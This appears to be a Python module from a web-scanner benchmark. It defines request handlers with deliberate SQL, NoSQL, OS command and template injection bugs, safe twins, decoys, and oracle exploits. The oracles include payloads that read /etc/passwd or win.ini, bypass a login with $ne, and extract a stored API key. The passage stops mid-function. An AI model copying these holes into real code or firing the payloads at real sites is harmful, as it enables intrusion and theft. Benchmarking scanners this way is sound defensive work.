"""The cases of the application benchmark: every bug, its fixed twin, the lookalikes, and their oracles.

A variant is one way a class of bug shows up in a real application, written as a request handler. Each
variant has two handlers, the bug and the fix, which take the same request; a decoy variant has only a safe
handler that looks like a bug. Each variant also has an oracle: an exploit, written for this benchmark and
independent of any scanner's payloads, that must succeed on the bug and fail on the fix and the decoy. The
unit tests run every oracle against a live site, so no case's label rests on its handler's name.

``CLASSES`` lists the classes and the rules that report each in ZAP 2.17.1 or WireZap. A class with no
rules in either is ``uncovered``: its cases are scored for neither product but show what both miss.
"""

import base64
from dataclasses import dataclass
import hashlib
import hmac
import html
import json
import ntpath
import posixpath
import re
import sqlite3
import threading
import time
from urllib.parse import quote, unquote, urljoin, urlsplit
import xml.etree.ElementTree as ElementTree

from fixture_wirezap_appbench_kit import (
    FILE_ROOT, HTML, JSON, WINDOWS_ROOT, LdapError, Reply, WhereError, XmlRefused, XmlTooLarge, XPathError,
    count_rows, csp, expand_xml, fetch, json_reply, ldap_escape, ldap_match, mongo_match, page, private,
    qs_nested, read_file, render_template, rows_html, run_cmd, run_shell, xpath_literal, xpath_select,
)

# PTK reports what it finds in the browser under IDs from 200000; its DAST checks for server issues are not
# DOM issues. Stock ZAP ships the DOM XSS add-on's rule 40026 instead.
_PTK_SERVER_CHECKS = frozenset({200000, 200001, 200002, 200004, 200023})
DOM_RULES = (frozenset(range(200000, 230001)) - _PTK_SERVER_CHECKS) | {40026}

# class: (category, rules, title). A rule ID counts every alert of the rule; "ID-n" counts that alert only.
CLASSES = {
    "sqli": ("injection", frozenset({40018, 40019, 40020, 40021, 40022, 40024, 40027, 200000}), "SQL injection"),
    "nosqli": ("injection", frozenset({40033, 90039}), "NoSQL injection"),
    "command-injection": ("injection", frozenset({90020, 90037, 200001}), "OS command injection"),
    "template-injection": ("injection", frozenset({90035, 90036, 90025}),
                           "Server-side template and expression injection"),
    "xpath-injection": ("injection", frozenset({90021}), "XPath injection"),
    "ldap-injection": ("injection", frozenset({40015}), "LDAP injection"),
    "xxe": ("injection", frozenset({90023}), "XML external entities"),
    "entity-expansion": ("injection", frozenset({40044}), "Entity and alias expansion (billion laughs)"),
    # 43 finds a file inclusion: a parameter that makes the page include a local file's source.
    "path-traversal": ("injection", frozenset({6, 43, 300001}), "Path traversal and local file inclusion"),
    "crlf-injection": ("injection", frozenset({40003}), "Header injection (CRLF)"),
    "xss-reflected": ("xss", frozenset({40012, 200002}), "Reflected XSS"),
    "xss-stored": ("xss", frozenset({40014}), "Stored XSS"),
    "dom-xss": ("browser", DOM_RULES, "DOM-based XSS"),
    "open-redirect": ("access", frozenset({20019, 10028, 200023}), "Open redirect"),
    "ssrf": ("access", frozenset({40046}), "Server-side request forgery"),
    "cors-reflection": ("access", frozenset({"40040-3"}), "CORS that trusts any origin with credentials"),
    "csrf": ("access", frozenset({10202, 20012}), "Cross-site request forgery"),
    "forbidden-bypass": ("access", frozenset({40038}), "Access check bypassed by path or header"),
    "insecure-method": ("access", frozenset({90028}), "Dangerous HTTP methods enabled"),
    "idor": ("access", frozenset(), "Object reference without an owner check (IDOR/BOLA)"),
    "mass-assignment": ("access", frozenset(), "Mass assignment"),
    "jwt-none": ("access", frozenset(), "JWT accepted without a signature"),
    "prototype-pollution": ("injection", frozenset(), "Server-side prototype pollution"),
    "sensitive-file": ("exposure", frozenset({40034, 40035, 40042, 40028, 40029, 40032, 41, 42, 10045, 200004}),
                       "Exposed configuration and source files"),
    "backup-file": ("exposure", frozenset({10095}), "Backup copies of pages"),
    "directory-listing": ("exposure", frozenset({0, 10033}), "Directory listing"),
    "error-disclosure": ("exposure", frozenset({90022, 10023}), "Errors that disclose internals"),
    "version-disclosure": ("exposure", frozenset({10036, 10037, 10061}), "Software versions in headers"),
    "private-ip": ("exposure", frozenset({2}), "Private IP address disclosure"),
    "pii-disclosure": ("exposure", frozenset({10062}), "Card numbers in pages"),
    "java-serialization": ("exposure", frozenset({90001, 90002}), "Java serialized objects sent to the client"),
    "session-id-url": ("exposure", frozenset({3}), "Session identifier in the URL"),
    "credentials-url": ("exposure", frozenset({10024}), "Credentials sent in the URL"),
    "clickjacking": ("configuration", frozenset({10020}), "Framable page"),
    "csp-missing": ("configuration", frozenset({10038}), "No enforced content security policy"),
    "csp-weak": ("configuration", frozenset({10055}), "Content security policy that allows script injection"),
    "nosniff-missing": ("configuration", frozenset({10021}), "No X-Content-Type-Options"),
    "cookie-httponly": ("configuration", frozenset({10010}), "Session cookie readable by scripts"),
    "cookie-samesite": ("configuration", frozenset({10054}), "Session cookie without SameSite"),
    "cookie-poisoning": ("configuration", frozenset({10029}), "Cookie value set by request input"),
    "cors-wildcard": ("configuration", frozenset({10098, "40040-2"}), "Internal data shared with any origin"),
    "vulnerable-library": ("supply-chain", frozenset({10003}), "JavaScript library with known vulnerabilities"),
    "malicious-script-domain": ("supply-chain", frozenset({10115}), "Script from a compromised CDN domain"),
    "sri-missing": ("supply-chain", frozenset({90003}), "Third-party resource without integrity"),
}
CATEGORIES = ("injection", "xss", "browser", "access", "exposure", "configuration", "supply-chain")
CATEGORY_TITLES = {"injection": "Injection", "xss": "Cross-site scripting", "browser": "DOM, in the browser",
                   "access": "Access and routing", "exposure": "Exposure", "configuration": "Configuration",
                   "supply-chain": "Supply chain"}
RULE_CLASS = {rule: name for name, (_, rules, _) in CLASSES.items() for rule in rules}


def rule_id(rule):
    return int(str(rule).split("-")[0])


def alert_class(plugin_id, alert_ref):
    return RULE_CLASS.get(alert_ref) or RULE_CLASS.get(plugin_id)


def uncovered(cls):
    return not CLASSES[cls][1]


# Request shapes: the method and where the input goes.
SHAPES = {
    "query": ("GET", "query"), "page": ("GET", "none"), "asset": ("GET", "none"), "probe": ("GET", "none"),
    "form": ("POST", "form"), "multipart": ("POST", "multipart"), "json": ("POST", "json"),
    "xml": ("POST", "xml"), "yaml": ("POST", "yaml"), "graphql": ("POST", "graphql"),
    "cookie": ("GET", "cookie"), "header": ("GET", "header"),
}
# A scanner names a parameter in these locations by its name; elsewhere a case is matched by its page.
NAMED_LOCATIONS = frozenset({"query", "form", "multipart", "json", "cookie", "header"})
# The classes whose rules attack a parameter and name it; the others' alerts are about a page or a response.
NAMED_CLASSES = frozenset({"sqli", "nosqli", "command-injection", "template-injection", "xpath-injection",
                           "ldap-injection", "path-traversal", "crlf-injection", "xss-reflected", "open-redirect", "ssrf"})

# Realistic names for each kind of parameter; each case draws its own.
ROLES = {
    "search": ("q", "query", "term", "keyword", "search"), "id": ("id", "record", "item", "ref_id"),
    "sort": ("sort", "order", "orderBy", "sortBy"), "email": ("email", "login", "user_email"),
    "username": ("username", "user", "login"), "password": ("password", "passwd", "secret"),
    "customer": ("customer", "account", "client"), "name": ("name", "company", "org"),
    "slug": ("slug",), "tenant": ("tenant", "workspace", "org_id"), "owner": ("owner", "assignee", "created_by"),
    "host": ("host", "hostname", "address", "target"), "filename": ("filename", "export_name", "archive"),
    "size": ("size", "dimensions", "resize"), "repo": ("repository", "repo_url", "remote"),
    "template": ("template", "greeting", "layout"), "note": ("note", "memo", "footer"),
    "title": ("title", "heading", "label"), "file": ("file", "name", "doc", "attachment"),
    "path": ("path", "location", "filepath"), "next": ("next", "returnTo", "redirect", "continue", "dest"),
    "url": ("url", "target_url", "endpoint", "webhook", "link"), "src": ("src", "image_url", "avatar_url"),
    "lang": ("lang", "locale", "language"), "text": ("message", "comment", "body", "text"),
    "view": ("view", "tab", "mode", "panel"), "format": ("format", "fmt", "output"),
    "period": ("period", "month", "range"), "theme": ("theme", "skin", "appearance"),
    "callback": ("callback", "notify_url", "hook"), "markdown": ("markdown", "content", "description"),
    "topic": ("topic", "section", "chapter"), "display": ("display_name", "nickname", "full_name"),
    "draft": ("draft", "notes"), "signature": ("signature", "footer_text"), "campaign": ("ref", "campaign", "promo"),
    "back": ("back", "return", "origin"), "contact": ("contact", "full_name", "person"),
    "sku": ("sku", "product_code", "part"), "redirect_uri": ("redirect_uri",), "token": ("token",),
}


@dataclass(frozen=True)
class Field:
    role: str          # a key of ROLES, or a literal parameter name
    sample: str
    labelled: bool     # whether the bug (or the decoy's lookalike) reads it


def P(role, sample):
    return Field(role, sample, True)


def F(role, sample):
    return Field(role, sample, False)


@dataclass(frozen=True)
class Variant:
    cls: str
    name: str
    shape: str
    fields: tuple
    make: object       # make(ctx, case, safe) -> handler(request) -> Reply
    attack: object     # attack(probe, case) -> bool
    note: str
    decoy: bool = False
    copies: int = 2
    member: bool = False
    mechanisms: tuple = ()
    exempt: frozenset = frozenset()
    related: int = 0   # further pages the case owns (a stored item's display page, an action URL)
    files: tuple = ()  # multipart file parts: (role, filename, content type, content)
    template: str = "" # the body of an xml, yaml or graphql request, with {name} for each field
    extras: bool = True
    probe: tuple = ()  # for a probe case: the files it adds under its folder
    twin_fields: tuple = None  # the fix's own request fields, where the fix changes the request
    twin_shape: str = ""


@dataclass(frozen=True)
class Case:
    id: str
    cls: str
    variant: str
    kind: str          # "vulnerable", "twin" or "decoy"
    shape: str
    method: str
    location: str
    path: str
    names: tuple       # (role, parameter name) pairs
    fields: tuple      # (parameter name, sample) pairs, labelled ones first
    labelled: tuple    # the parameter names the bug reads
    files: tuple       # (parameter name, filename, content type, content)
    template: str
    mechanism: str
    member: bool
    related: tuple     # further paths the case owns
    alert_paths: tuple
    alert_prefixes: tuple
    exempt: frozenset
    host: str = ""     # "" for the main site, or the name of a legacy or decoy host

    @property
    def vulnerable(self):
        return self.kind == "vulnerable"

    @property
    def param(self):
        return self.labelled[0] if self.labelled else ""

    def n(self, role):
        """The parameter name the case uses for a role."""
        return dict(self.names).get(role, role)

    def sample(self, name):
        return dict(self.fields).get(name, "")

    def scored_params(self):
        """The parameter names an alert for the case can carry, or (None,) where it is matched by page."""
        if self.cls in NAMED_CLASSES and self.location in NAMED_LOCATIONS and self.labelled:
            return tuple(self.labelled)
        return (None,)

    def matches(self, path):
        return path in self.alert_paths or any(path.startswith(prefix) for prefix in self.alert_prefixes)


VARIANTS = []


def variant(cls, name, shape, fields, make, attack, note, **options):
    if cls not in CLASSES or shape not in SHAPES:
        raise ValueError(f"{cls} {shape}")
    VARIANTS.append(Variant(cls, name, shape, tuple(fields), make, attack, note, **options))


def decoy(cls, name, shape, fields, make, attack, note, **options):
    variant(cls, name, shape, fields, lambda ctx, case, safe, m=make: m(ctx, case), attack, note, decoy=True,
            copies=options.pop("copies", 1), **options)


CSP_EXEMPT = frozenset({"csp-missing", "csp-weak"})
SECRET_PREFIX = "sk_live_"
WRONG_PREFIX = "sk_test_"
ORACLE_HOST = "oracle.invalid"


def own_origin(request):
    return "http://" + request.headers.get("host", "127.0.0.1")


def error_page(status=500, user=None):
    reference = hashlib.sha1(str(time.time_ns()).encode()).hexdigest()[:10]
    return page("Something went wrong", f"<p>We could not complete that request. Reference <code>{reference}</code>."
                f"</p>", status=status, user=user)


def no_csp(reply):
    reply.drop = tuple(reply.drop) + ("content-security-policy",)
    return reply


# ==== SQL injection ===================================================================================

def _secret_condition(true):
    prefix = SECRET_PREFIX if true else WRONG_PREFIX
    return f"(SELECT substr(secret,1,{len(prefix)}) FROM api_keys WHERE id=1)='{prefix}'"


def _sql_listing(ctx, build, render, *, verbose=False, json_errors=False):
    def handler(request, case):
        try:
            rows = ctx.sql(*build(request, case))
        except sqlite3.Error as error:
            if verbose:
                return page("Error", f"<pre>sqlite3.OperationalError: {html.escape(str(error))}</pre>", status=500)
            if json_errors:
                return json_reply({"error": "internal error"}, status=500)
            return error_page()
        except ValueError as error:
            if json_errors:
                return json_reply({"error": str(error)}, status=400)
            return page("Invalid request", f"<p>{html.escape(str(error))}</p>", status=400)
        return render(request, case, rows)
    return handler


def _bind(ctx, case, safe, unsafe_sql, safe_sql, render, **options):
    build = safe_sql if safe else unsafe_sql
    handler = _sql_listing(ctx, build, render, **options)
    return lambda request: handler(request, case)


def _html_rows(title, columns):
    return lambda request, case, rows: page(title, rows_html(rows, columns), user=request.user)


def _json_rows(columns):
    return lambda request, case, rows: json_reply({"items": [dict(zip(columns, row)) for row in rows]})


def _boolean_attack(payload, measure=count_rows, field=None):
    """Inject a condition on the stored secret: the bug's response follows it, the fix's does not."""
    def attack(probe, case):
        name = field or case.param
        hit = probe.send(case, {name: payload(_secret_condition(True))})
        miss = probe.send(case, {name: payload(_secret_condition(False))})
        return hit.status < 500 and measure(hit.body) > 0 and measure(miss.body) == 0
    return attack


def _like(request, case):
    value = request.arg(case.param, case.location)
    return (f"SELECT id, name, owner, status FROM projects WHERE private = 0 AND name LIKE '%{value}%' ORDER BY id",)


variant("sqli", "like-search", "query", [P("search", "launch")],
        lambda ctx, case, safe: _bind(ctx, case, safe, _like, lambda r, c: (
            "SELECT id, name, owner, status FROM projects WHERE private = 0 AND name LIKE ? ORDER BY id",
            (f"%{r.arg(c.param, c.location)}%",)), _html_rows("Projects", ("ID", "Name", "Owner", "Status"))),
        _boolean_attack(lambda cond: f"zz%' OR {cond} AND '%'='"),
        "A search box builds a LIKE clause by concatenation; errors show a generic page.")


def _numeric(request, case):
    return (f"SELECT id, name, status FROM projects WHERE private = 0 AND id = {request.arg(case.param, case.location)}",)


def _numeric_safe(request, case):
    value = request.arg(case.param, case.location)
    if not re.fullmatch(r"[0-9]{1,9}", value):
        raise ValueError("id must be a number")
    return ("SELECT id, name, status FROM projects WHERE private = 0 AND id = ?", (int(value),))


variant("sqli", "numeric-api", "query", [P("id", "2")],
        lambda ctx, case, safe: _bind(ctx, case, safe, _numeric, _numeric_safe, _json_rows(("id", "name", "status")),
                                      json_errors=True),
        _boolean_attack(lambda cond: f"0 OR {cond}"),
        "A JSON API puts a numeric ID into its query unquoted.")


def _order(request, case):
    return (f"SELECT id, name, budget FROM projects WHERE private = 0 ORDER BY {request.arg(case.param, case.location)}",)


def _order_safe(request, case):
    column = request.arg(case.param, case.location)
    column = column if column in ("id", "name", "budget", "status") else "id"
    return (f"SELECT id, name, budget FROM projects WHERE private = 0 ORDER BY {column}",)


def _first_column(body):
    return re.findall(r"<tr data-row><td>(\d+)</td>", body)


def _order_attack(probe, case):
    hit = probe.send(case, {case.param: f"(CASE WHEN {_secret_condition(True)} THEN name ELSE budget END)"})
    miss = probe.send(case, {case.param: f"(CASE WHEN {_secret_condition(False)} THEN name ELSE budget END)"})
    return hit.status == 200 and miss.status == 200 and _first_column(hit.body) != _first_column(miss.body)


variant("sqli", "order-by", "query", [P("sort", "name")],
        lambda ctx, case, safe: _bind(ctx, case, safe, _order, _order_safe,
                                      _html_rows("Projects by column", ("ID", "Name", "Budget"))),
        _order_attack, "A sortable table passes the sort column straight into ORDER BY.")


def _login_sql(ctx, case, safe):
    def handler(request):
        email = request.arg(case.n("email"), case.location)
        password = request.arg(case.n("password"), case.location)
        try:
            if safe:
                rows = ctx.sql("SELECT role FROM accounts WHERE email = ? AND password = ?", (email, password))
            else:
                rows = ctx.sql(f"SELECT role FROM accounts WHERE email = '{email}' AND password = '{password}'")
        except sqlite3.Error:
            return error_page()
        if rows:
            return page("Partner portal", f"<p>Welcome back. You are signed in as a {html.escape(rows[0][0])}.</p>")
        return page("Partner sign-in", "<p class=error>Incorrect email or password.</p>")
    return handler


def _login_attack(probe, case):
    hit = probe.send(case, {case.n("email"): f"' OR {_secret_condition(True)} --", case.n("password"): "x"})
    miss = probe.send(case, {case.n("email"): f"' OR {_secret_condition(False)} --", case.n("password"): "x"})
    return "Welcome back" in hit.body and "Welcome back" not in miss.body


variant("sqli", "login-form", "form", [P("email", "ada@acme.test"), P("password", "not-my-password")], _login_sql,
        _login_attack, "A partner sign-in form concatenates both fields into its query.", extras=False)


def _json_filter(request, case):
    return ("SELECT id, customer, amount FROM invoices WHERE status = ? AND customer = '"
            + str(request.arg(case.param, case.location)) + "'", (request.arg("status", "json") or "open",))


variant("sqli", "json-filter", "json", [P("customer", "Initech"), F("status", "open")],
        lambda ctx, case, safe: _bind(ctx, case, safe, _json_filter, lambda r, c: (
            "SELECT id, customer, amount FROM invoices WHERE status = ? AND customer = ?",
            (r.arg("status", "json") or "open", str(r.arg(c.param, c.location)))),
            _json_rows(("id", "customer", "amount")), json_errors=True),
        _boolean_attack(lambda cond: f"zz' OR {cond} AND '1'='1"),
        "A JSON filter binds one field and concatenates the other.")


def _verbose(request, case):
    return (f"SELECT id, name, tier FROM customers WHERE name = '{request.arg(case.param, case.location)}'",)


variant("sqli", "verbose-error", "query", [P("name", "Initech")],
        lambda ctx, case, safe: _bind(ctx, case, safe, _verbose, lambda r, c: (
            "SELECT id, name, tier FROM customers WHERE name = ?", (r.arg(c.param, c.location),)),
            _html_rows("Customer", ("ID", "Name", "Tier")), verbose=True),
        _boolean_attack(lambda cond: f"zz' OR {cond} AND '1'='1"),
        "A customer lookup shows the database's own error message.", exempt=frozenset({"error-disclosure"}))

_GRAPHQL_ARG = re.compile(r'project\(\s*slug\s*:\s*"((?:\\.|[^"\\])*)"\s*\)')


def _graphql(ctx, case, safe):
    def handler(request):
        body = request.json if isinstance(request.json, dict) else {}
        query = body.get("query", "")
        variables = body.get("variables") or {}
        match = _GRAPHQL_ARG.search(query) if isinstance(query, str) else None
        if match:
            slug = json.loads('"' + match.group(1) + '"') if "\\" in match.group(1) else match.group(1)
        elif isinstance(variables, dict) and "slug" in variables:
            slug = str(variables["slug"])
        else:
            return json_reply({"errors": [{"message": "Cannot query field on type Query"}]}, status=400)
        try:
            if safe:
                rows = ctx.sql("SELECT id, name, budget FROM projects WHERE slug = ?", (slug,))
            else:
                rows = ctx.sql(f"SELECT id, name, budget FROM projects WHERE slug = '{slug}'")
        except sqlite3.Error:
            return json_reply({"data": None, "errors": [{"message": "Internal server error"}]})
        return json_reply({"data": {"project": [{"id": r[0], "name": r[1], "budget": r[2]} for r in rows]}})
    return handler


variant("sqli", "graphql-argument", "graphql", [P("slug", "apollo")], _graphql,
        _boolean_attack(lambda cond: f"zz' OR {cond} AND '1'='1"),
        "A GraphQL resolver interpolates an argument into SQL.",
        template='query { project(slug: "{slug}") { id name budget } }', extras=False)


def _tenant(request, case):
    return (f"SELECT id, name, tier FROM customers WHERE name LIKE '{request.arg(case.param, case.location)}%'",)


variant("sqli", "cookie-tenant", "cookie", [P("tenant", "Init")],
        lambda ctx, case, safe: _bind(ctx, case, safe, _tenant, lambda r, c: (
            "SELECT id, name, tier FROM customers WHERE name LIKE ?", (r.arg(c.param, c.location) + "%",)),
            _html_rows("Usage by tenant", ("ID", "Name", "Tier"))),
        _boolean_attack(lambda cond: f"zz%' OR {cond} AND '%'='"),
        "A usage report reads the tenant from a cookie into a LIKE clause.", copies=1, extras=False)


def _token_search(ctx, case):
    def handler(request):
        words = [w for w in re.findall(r"[a-z0-9]+", request.arg(case.param, case.location).lower()) if len(w) > 0]
        rows = [row for row in ctx.sql("SELECT id, name, description FROM projects WHERE private = 0 ORDER BY id")
                if any(w in (row[1] + " " + row[2]).lower().split() for w in words)]
        return page("Search", rows_html([(r[0], r[1]) for r in rows], ("ID", "Name")), user=request.user)
    return handler


decoy("sqli", "token-search", "query", [P("search", "launch plan")], _token_search,
      _boolean_attack(lambda cond: f"zz%' OR {cond} AND '%'='"),
      "A full-text search matches any word of the query, so extra words change the results.", copies=2)


def _dsl_search(ctx, case):
    def handler(request):
        text = request.arg(case.param, case.location)
        tokens = re.findall(r'(\w+):("(?:[^"]*)"|\S+)|("[^"]*"|\S+)', text)
        if text.count('"') % 2 or text.count("'") % 2:
            position = max(text.rfind('"'), text.rfind("'"))
            return page("Search", f"<p class=error>Invalid query: unterminated string at position {position}.</p>",
                        status=400)
        filters = {k: v.strip('"') for k, v, _ in tokens if k}
        words = [w.strip('"').lower() for _, _, w in tokens if w]
        rows = [row for row in ctx.sql("SELECT id, name, owner, status FROM projects WHERE private = 0")
                if all(str(dict(zip(("id", "name", "owner", "status"), row)).get(k, "")).lower() == v.lower()
                       for k, v in filters.items()) and all(w in row[1].lower() for w in words)]
        return page("Search", rows_html(rows, ("ID", "Name", "Owner", "Status")), user=request.user)
    return handler


decoy("sqli", "query-language", "query", [P("search", "status:open launch")], _dsl_search,
      _boolean_attack(lambda cond: f"zz%' OR {cond} AND '%'='"),
      "A search box with its own query language reports syntax errors in the query, not the database's.")


# ==== NoSQL injection =================================================================================

def _members(ctx):
    return ctx.members


def _qs_login(ctx, case, safe):
    def handler(request):
        pairs = list(request.form.items())
        fields = qs_nested(pairs)
        user, password = fields.get(case.n("username")), fields.get(case.n("password"))
        if safe and not (isinstance(user, str) and isinstance(password, str)):
            return page("Sign in", "<p class=error>Invalid input.</p>", status=400)
        query = {"username": user, "password": password}
        try:
            found = [m for m in _members(ctx) if mongo_match(m, query)[0]]
        except WhereError:
            return error_page()
        if found:
            return page("Team space", f"<p>Welcome back, {html.escape(found[0]['username'])}.</p>")
        return page("Sign in", "<p class=error>Invalid username or password.</p>")
    return handler


def _qs_attack(probe, case):
    hit = probe.send_fields(case, [(case.n("username") + "[$ne]", "nobody"), (case.n("password") + "[$ne]", "x")])
    return "Welcome back" in hit.body


variant("nosqli", "query-operator-login", "form", [P("username", "ada"), P("password", "not-my-password")],
        _qs_login, _qs_attack, "An Express sign-in passes qs-parsed fields to a MongoDB query, so a[$ne]=x is "
        "an operator.", extras=False)


def _json_login(ctx, case, safe):
    def handler(request):
        body = request.json if isinstance(request.json, dict) else {}
        email, password = body.get(case.n("email")), body.get(case.n("password"))
        if safe and not (isinstance(email, str) and isinstance(password, str)):
            return json_reply({"error": "email and password must be strings"}, status=400)
        try:
            found = [m for m in _members(ctx) if mongo_match(m, {"email": email, "password": password})[0]]
        except WhereError as error:
            return json_reply({"error": str(error)}, status=500)
        if found:
            return json_reply({"token": "eyJ" + hashlib.sha1(found[0]["email"].encode()).hexdigest(),
                               "user": found[0]["username"]})
        return json_reply({"error": "invalid credentials"}, status=401)
    return handler


def _json_login_attack(probe, case):
    hit = probe.send(case, {case.n("email"): {"$ne": None}, case.n("password"): {"$ne": None}})
    return hit.status == 200 and '"token"' in hit.body


variant("nosqli", "json-operator-login", "json", [P("email", "ada@acme.test"), P("password", "not-my-password")],
        _json_login, _json_login_attack, "A JSON sign-in hands the parsed body to MongoDB, so objects become "
        "operators.", extras=False)


def _where(ctx, case, safe):
    def handler(request):
        owner = request.arg(case.param, case.location)
        try:
            if safe:
                docs = [d for d in ctx.documents if mongo_match(d, {"owner": owner})[0]]
                delay = 0.0
            else:
                docs, delay = [], 0.0
                for document in ctx.documents:
                    matched, slept = mongo_match(document, {"$where": f"this.owner == '{owner}'"})
                    delay = max(delay, slept)
                    if matched:
                        docs.append(document)
        except WhereError as error:
            return json_reply({"error": f"MongoServerError: {error}"}, status=500)
        return json_reply({"items": [{"id": d["id"], "title": d["title"]} for d in docs]}, delay=delay)
    return handler


def _where_attack(probe, case):
    hit = probe.send(case, {case.param: "zz' || this.private == true || 'a' == 'b"})
    miss = probe.send(case, {case.param: "zz' || this.private == 'never' || 'a' == 'b"})
    return count_rows(hit.body) > 0 and count_rows(miss.body) == 0


variant("nosqli", "where-clause", "query", [P("owner", "ada")], _where, _where_attack,
        "A document filter builds a $where JavaScript expression from the owner name.")


# ==== OS command injection ============================================================================

_HOST = re.compile(r"[A-Za-z0-9](?:[A-Za-z0-9.-]{0,251}[A-Za-z0-9])?")


def _ping(ctx, case, safe):
    def handler(request):
        host = request.arg(case.param, case.location)
        if safe:
            if not _HOST.fullmatch(host):
                return page("Network check", "<p class=error>Enter a host name or address.</p>", status=400)
            output = f"PING {host}: 1 packet transmitted, 1 received\n"
        else:
            output, _ = run_shell(f"ping -c 1 {host}")
        return page("Network check", f"<pre>{html.escape(output)}</pre>", user=request.user)
    return handler


def _shell_read_attack(probe, case):
    return "root:x:0:0" in probe.send(case, {case.param: "status.acme.test;cat /etc/passwd"}).body


variant("command-injection", "ping-host", "query", [P("host", "status.acme.test")], _ping, _shell_read_attack,
        "A diagnostics page runs ping through a shell and shows its output.")


def _nslookup(ctx, case, safe):
    def handler(request):
        host = request.arg(case.param, case.location)
        if safe and not _HOST.fullmatch(host):
            return page("DNS lookup", "<p class=error>Enter a host name.</p>", status=400)
        output = "" if safe else run_cmd(f"nslookup {host}")[0]
        return page("DNS lookup", f"<pre>Server:  dns01.acme.local\nAddress:  10.0.0.2\n\n{html.escape(output)}</pre>",
                    user=request.user)
    return handler


def _nslookup_attack(probe, case):
    return "[fonts]" in probe.send(case, {case.param: "mail.acme.test & type C:\\Windows\\win.ini"}).body


variant("command-injection", "nslookup-windows", "form", [P("host", "mail.acme.test")], _nslookup, _nslookup_attack,
        "A Windows admin tool passes the host to cmd.exe.", exempt=frozenset({"private-ip"}))

_FILENAME = re.compile(r"[A-Za-z0-9_-]{1,64}")


def _timed(name, command, ok_pattern):
    def make(ctx, case, safe):
        def handler(request):
            value = request.arg(case.param, case.location)
            if safe and not ok_pattern.fullmatch(value):
                return page(name, "<p class=error>That value is not allowed.</p>", status=400)
            delay = 0.0 if safe else run_shell(command.format(value))[1]
            return page(name, "<p>Your request has been queued. We will email you when it is ready.</p>",
                        user=request.user, delay=delay)
        return handler
    return make


def _sleep_attack(probe, case):
    base = probe.send(case, {})
    slow = probe.send(case, {case.param: f"{case.sample(case.param)};sleep 3;"})
    return slow.seconds - base.seconds >= 2.5


variant("command-injection", "blind-export", "form", [P("filename", "q3-report")],
        _timed("Export", "tar czf /tmp/{}.tgz /srv/acme/reports", _FILENAME), _sleep_attack,
        "An export job runs tar through a shell; nothing of its output is shown.")
variant("command-injection", "image-resize", "multipart", [P("size", "800x600")],
        _timed("Resize", "convert /tmp/upload.png -resize {} /tmp/out.png", re.compile(r"[0-9]{1,4}x[0-9]{1,4}")),
        _sleep_attack, "An image upload resizes through ImageMagick in a shell.",
        files=(("image", "photo.png", "image/png", "PNG-DATA"),))


def _git(ctx, case, safe):
    def handler(request):
        url = str(request.arg(case.param, case.location))
        argv = ["git", "ls-remote"] + (["--"] if safe else []) + [url]
        if not safe and url.startswith("--upload-pack="):
            output = run_shell(url.split("=", 1)[1])[0]
            return json_reply({"error": "fatal: Could not read from remote repository.", "detail": output}, status=422)
        if re.fullmatch(r"https://[\w.-]+/[\w./-]+\.git", url):
            return json_reply({"refs": {"HEAD": "4f2a9c1", "refs/heads/main": "4f2a9c1"}})
        return json_reply({"error": f"fatal: '{argv[-1]}' does not appear to be a git repository"}, status=422)
    return handler


def _git_attack(probe, case):
    return "root:x:0:0" in probe.send(case, {case.param: "--upload-pack=cat /etc/passwd"}).body


variant("command-injection", "git-argument", "json", [P("repo", "https://git.acme.test/acme/site.git")], _git,
        _git_attack, "A repository check runs git without a shell, but an argument that starts with -- is an "
        "option (argument injection).")


# ==== Template and expression injection ===============================================================

def _templated(name, opening, closing, *, error=None):
    def make(ctx, case, safe):
        def handler(request):
            text = str(request.arg(case.param, case.location))
            if safe:
                rendered = text.replace(opening + " name " + closing, "Ada")
            else:
                rendered = render_template(text.replace(opening + " name " + closing, "Ada"), opening, closing)
                if error and opening in rendered and closing in rendered[rendered.find(opening):]:
                    return page(name, f"<pre>{html.escape(error)}</pre>", status=500)
            body = f'<div class="preview">{html.escape(rendered)}</div>'
            return (json_reply({"preview": rendered}) if case.location == "json"
                    else page(name, body, user=request.user))
        return handler
    return make


def _template_attack(opening, closing):
    def attack(probe, case):
        return "1787569" in probe.send(case, {case.param: f"x {opening} 1337*1337 {closing} y"}).body
    return attack


variant("template-injection", "jinja-preview", "form", [P("template", "Hi {{ name }}, your invoice is ready.")],
        _templated("Email preview", "{{", "}}"), _template_attack("{{", "}}"),
        "An email preview renders the user's text as a Jinja template.")
variant("template-injection", "freemarker-note", "query", [P("note", "Thanks for your business")],
        _templated("Invoice note", "${", "}", error="freemarker.core.ParseException: Syntax error in template"),
        _template_attack("${", "}"), "An invoice footer is rendered by FreeMarker from the request.",
        exempt=frozenset({"error-disclosure"}))
variant("template-injection", "erb-title", "json", [P("title", "Monthly summary")],
        _templated("Report title", "<%=", "%>"), _template_attack("<%=", "%>"),
        "A report title is rendered with ERB.")


def _el(ctx, case, safe):
    def handler(request):
        email = request.arg(case.param, case.location)
        if re.fullmatch(r"[^@\s]+@[^@\s]+\.[a-z]{2,}", email):
            return page("Profile", "<p>Saved.</p>", user=request.user)
        if safe:
            message = f"{email} is not a valid email address"
        else:
            message = render_template(render_template(f"{email} is not a valid email address", "${", "}"), "#{", "}")
        return page("Profile", f"<p class=error>{html.escape(message)}</p>", status=400, user=request.user)
    return handler


variant("template-injection", "el-validation", "query", [P("email", "ada@acme.test")], _el,
        _template_attack("${", "}"), "A validation message interpolates the rejected value as a Java EL "
        "expression, as in CVE-2018-16621.", exempt=frozenset({"credentials-url"}))


def _stored_template(ctx, case, safe):
    store = ctx.state.setdefault(case.id, {"signature": "Ada Lovelace, Acme"})

    def save(request):
        store["signature"] = str(request.arg(case.param, case.location))[:500]
        return page("Signature", f'<p>Saved. <a href="{case.related[0]}">Preview your signature</a>.</p>',
                    user=request.user)

    def preview(request):
        text = store["signature"]
        rendered = text if safe else render_template(text, "{{", "}}")
        return page("Signature preview", f'<div class="preview">{html.escape(rendered)}</div>', user=request.user)
    ctx.route("GET", case.related[0], preview)
    return save


def _stored_template_attack(probe, case):
    probe.send(case, {case.param: "Regards {{ 31*37 }}"})
    shown = probe.get(case.related[0])
    probe.send(case, {})
    return "1147" in shown.body


variant("template-injection", "stored-signature", "form", [P("signature", "Ada Lovelace, Acme")],
        _stored_template, _stored_template_attack, "A saved signature is rendered as a template on another page.",
        related=1)


# ==== XPath and LDAP injection ========================================================================

def _xpath_login(ctx, case, safe):
    def handler(request):
        user = request.arg(case.n("username"), case.location)
        password = request.arg(case.n("password"), case.location)
        if safe:
            predicate = f"name={xpath_literal(user)} and password={xpath_literal(password)}"
        else:
